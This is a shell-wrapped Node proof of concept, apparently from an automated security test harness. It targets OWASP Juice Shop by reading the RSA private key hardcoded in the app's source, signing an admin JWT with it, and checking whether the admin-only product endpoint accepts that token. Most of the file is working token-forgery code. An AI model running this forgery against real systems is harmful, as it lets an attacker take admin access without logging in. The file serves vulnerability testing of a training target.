#!/bin/sh
# ralph-poc-in: app
#
# G18 / A04: RSA private key is a string literal in the source (lib/insecurity.ts:15)
# and authorize() signs every JWT with it (lib/insecurity.ts:27, jwt.sign(user, privateKey,
# { algorithm: 'RS256' })). The source tree is public (OWASP Juice Shop default keypair),
# so anyone who reads the code holds the signing key and can mint a *legitimately signed*
# RS256 token for any identity — including role=admin — without logging in.
#
# This is distinct from G17 (HS256 key-confusion using the PUBLIC key as an HMAC secret):
# here the token is a real RS256 signature made with the private key that lives in source,
# i.e. the intended signing path, proving the secret-in-source is the root cause.
#
# Runs in the app container: reads the private key literal straight out of the bound-:ro
# lib/insecurity.ts and signs with the app's own installed jsonwebtoken.
#
# exit 0 = RS256 token signed with the in-source private key accepted on admin-only
#          POST /api/Products (E004) while the no-token baseline is rejected 401
# exit 3 = forged token rejected (defense held)
# exit 2 = preparation failure (source/module/base URL missing)
# other  = broken

cd /juice-shop 2>/dev/null || { echo "prep: /juice-shop missing"; exit 2; }

node -e '
(async () => {
  let fs, jwt, src, m, priv, base;
  try {
    fs  = require("fs");
    jwt = require("jsonwebtoken");
    src = fs.readFileSync("lib/insecurity.ts", "utf8");
    // Extract the private key literal exactly as it appears in source (escaped \r\n).
    m = src.match(/-----BEGIN RSA PRIVATE KEY-----[\s\S]*?-----END RSA PRIVATE KEY-----/);
    if (!m) throw new Error("private key literal not found in lib/insecurity.ts");
    priv = m[0].replace(/\\r\\n/g, "\n");
    base = process.env.SANDBOX_BASE_URL || "http://localhost:3000";
    if (!base) throw new Error("no base url");
  } catch (e) {
    console.error("prep failure:", e && e.message);
    process.exit(2);
  }

  let forged;
  try {
    // Same call shape the app uses: authorize({ data }) -> jwt.sign(user, privateKey, RS256)
    forged = jwt.sign(
      { data: { id: 31337, email: "attacker@evil.test", role: "admin" } },
      priv,
      { algorithm: "RS256", expiresIn: "6h" }
    );
  } catch (e) {
    console.error("prep failure (sign):", e && e.message);
    process.exit(2);
  }

  const url = base.replace(/\/$/, "") + "/api/Products";
  let r0, r1, body1;
  try {
    r0 = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ name: "poc-baseline", description: "no auth", price: 1 }),
    });
    r1 = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json", "Authorization": "Bearer " + forged },
      body: JSON.stringify({ name: "forged-rs256", description: "signed with in-source RSA private key", price: 1 }),
    });
    body1 = (await r1.text()).slice(0, 400);
  } catch (e) {
    console.error("request failure:", e && e.message);
    process.exit(2);
  }

  console.log("private key read from source: lib/insecurity.ts (RSA PRIVATE KEY literal)");
  console.log("POST " + url);
  console.log("  [baseline, no Authorization] -> HTTP " + r0.status);
  console.log("  RS256 token signed with in-source private key:");
  console.log("    " + forged);
  console.log("  [forged Bearer token]        -> HTTP " + r1.status);
  console.log("  response: " + body1);

  if (r0.status === 401 && r1.status >= 200 && r1.status < 300) {
    console.log("VULNERABLE: private key embedded in source lets anyone sign an admin RS256 token; admin-only POST /api/Products (E004) bypassed without login.");
    process.exit(0);
  }
  if (r1.status === 401) {
    console.log("defense held: token rejected");
    process.exit(3);
  }
  console.log("unexpected: baseline=" + r0.status + " forged=" + r1.status);
  process.exit(1);
})();
'
